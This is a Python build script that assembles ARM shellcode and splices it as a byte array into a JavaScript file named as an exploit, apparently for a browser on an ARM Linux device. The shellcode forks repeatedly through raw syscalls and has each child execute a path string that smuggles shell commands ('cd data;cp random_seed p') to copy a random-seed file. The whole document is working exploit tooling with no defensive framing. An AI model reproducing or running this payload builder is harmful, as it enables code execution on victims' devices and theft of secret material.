import subprocess, sys, re
N=int(sys.argv[1]); outjs=sys.argv[2]
asm=f""".arm
.syntax unified
.global _start
_start:
    push {{r4-r11,lr}}
    ldr r5, ={N}
    mov r6, #0
loop:
    mov r0, #17
    add r1, pc, #0x800
    bic r1, r1, #7
    mov r2, #0
    mov r3, #0
    mov r4, #0
    mov r7, #120
    svc #0
    cmp r0, #0
    beq child
    add r6, r6, #1
    subs r5, r5, #1
    bne loop
    mov r0, r6
    pop {{r4-r11,pc}}
child:
    adr r1, path
    str r1, [sp]
    adr r2, cstr
    str r2, [sp,#4]
    mov r2, #0
    str r2, [sp,#8]
    mvn r0, #0x63
    mov r2, sp
    mov r3, #0
    mov r4, #0
    movw r7, #0x183
    svc #0
    mov r0, #0
    mov r7, #1
    svc #0
    b .
.balign 4
path:
    .asciz "/data/chrome/;cd data;cp random_seed p"
cstr:
    .asciz "c"
"""
open('/tmp/spawn_count.s','w').write(asm)
subprocess.run(['arm-linux-gnueabihf-as','-o','/tmp/sh.o','/tmp/spawn_count.s'],check=True)
subprocess.run(['arm-linux-gnueabihf-ld','-Ttext=0','-o','/tmp/sh.elf','/tmp/sh.o'],check=True)
subprocess.run(['arm-linux-gnueabihf-objcopy','-O','binary','/tmp/sh.elf','/tmp/sh.bin'],check=True)
b=open('/tmp/sh.bin','rb').read()
js=open('/tmp/exploit_pidtid_j.js').read()
arr='var shell=['+','.join(str(x) for x in b)+'];'
js2=re.sub(r'var shell=\[[^]]*\];',arr,js,count=1)
open(outjs,'w').write(js2)
print('bytes',len(b))
